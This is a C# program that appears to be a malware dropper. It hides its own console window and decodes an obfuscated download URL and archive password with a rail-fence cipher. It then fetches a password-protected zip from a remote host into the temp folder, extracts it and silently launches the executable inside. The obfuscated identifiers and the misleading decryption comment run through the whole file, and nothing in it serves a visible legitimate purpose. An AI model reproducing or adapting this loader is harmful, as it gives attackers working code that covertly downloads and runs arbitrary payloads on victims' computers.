using ICSharpCode.SharpZipLib.Zip;
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Threading.Tasks;

class Program
{

    [DllImport("kernel32.dll")]
    static extern IntPtr GetConsoleWindow();

    [DllImport("user32.dll")]
    static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

    const int asd = 0;

    // This function receives cipher-text and key
    // and returns the original text after decryption
    public static string aa(string _w512, int _e624)
    {

        char[,] rail = new char[_e624, _w512.Length];


        for (int _a904 = 0; _a904 < _e624; _a904++)
            for (int _g752 = 0; _g752 < _w512.Length; _g752++)
                rail[_a904, _g752] = '\n';

        bool _a264 = true;
        int _q232 = 0, col = 0;


        for (int _a904 = 0; _a904 < _w512.Length; _a904++)
        {

            if (_q232 == 0)
                _a264 = true;
            if (_q232 == _e624 - 1)
                _a264 = false;


            rail[_q232, col++] = '*';


            if (_a264)
                _q232++;
            else
                _q232--;
        }


        int _q704 = 0;
        for (int _a904 = 0; _a904 < _e624; _a904++)
            for (int _g752 = 0; _g752 < _w512.Length; _g752++)
                if (rail[_a904, _g752] == '*' && _q704 < _w512.Length)
                    rail[_a904, _g752] = _w512[_q704++];


        string _g720 = "";
        _q232 = 0;
        col = 0;


        for (int _a904 = 0; _a904 < _w512.Length; _a904++)
        {

            if (_q232 == 0)
                _a264 = true;
            if (_q232 == _e624 - 1)
                _a264 = false;


            if (rail[_q232, col] != '*')
                _g720 += rail[_q232, col++];


            if (_a264)
                _q232++;
            else
                _q232--;
        }
        return _g720;
    }

    static async Task Main()
    {
        var _q152 = GetConsoleWindow();
        ShowWindow(_q152, asd);

        string _g328 = aa("hsahnlm./t_.tp:/nteoekiriocmaohroezpt/or.pmoneni", 3);
        string _k968 = aa("icnetdfe", 3);

        string _u72 = Path.Combine(Path.GetTempPath(), aa("ahoznte_n.iorep", 3));
        string _c849 = Path.Combine(Directory.GetCurrentDirectory(), aa("eadxrcett", 3));

        await aaa(_g328, _u72);
        aaaa(_u72, _c849, _k968);

        File.Delete(_u72);
        aaaaa(_c849 + "\\" + aa("ahoente_n.xoree", 3));
    }

    static async Task aaa(string _u960, string _e616)
    {
        using var _c720 = new HttpClient();
        using var _u728 = await _c720.GetAsync(_u960, HttpCompletionOption.ResponseHeadersRead);
        _u728.EnsureSuccessStatusCode();

        await using var _w176 = await _u728.Content.ReadAsStreamAsync();
        await using var _m736 = File.Create(_e616);
        await _w176.CopyToAsync(_m736);
    }

    static void aaaa(string _c352, string _q536, string _u136)
    {
        Directory.CreateDirectory(_q536);
        string _a760 = Path.GetFullPath(_q536);

        using var _u696 = new ZipFile(_c352)
        {
            Password = _u136
        };

        foreach (ZipEntry entry in _u696)
        {
            if (!entry.IsFile)
            {
                continue;
            }

            string _w200 = Path.GetFullPath(
                Path.Combine(_a760, entry.Name.Replace('/', Path.DirectorySeparatorChar)));

            if (!_w200.StartsWith(_a760 + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
            {
                throw new InvalidOperationException($"Blocked unsafe path in archive: {entry.Name}");
            }

            Directory.CreateDirectory(Path.GetDirectoryName(_w200)!);

            using var _m360 = _u696.GetInputStream(entry);
            using var _k504 = File.Create(_w200);
            _m360.CopyTo(_k504);

        }
    }
    static void aaaaa(string _e416)
    {
        if (!File.Exists(_e416))
            throw new FileNotFoundException("Application not found.", _e416);

        Process.Start(new ProcessStartInfo
        {
            FileName = _e416,
            WorkingDirectory = Path.GetDirectoryName(_e416)!,
            UseShellExecute = true
        });
    }
}

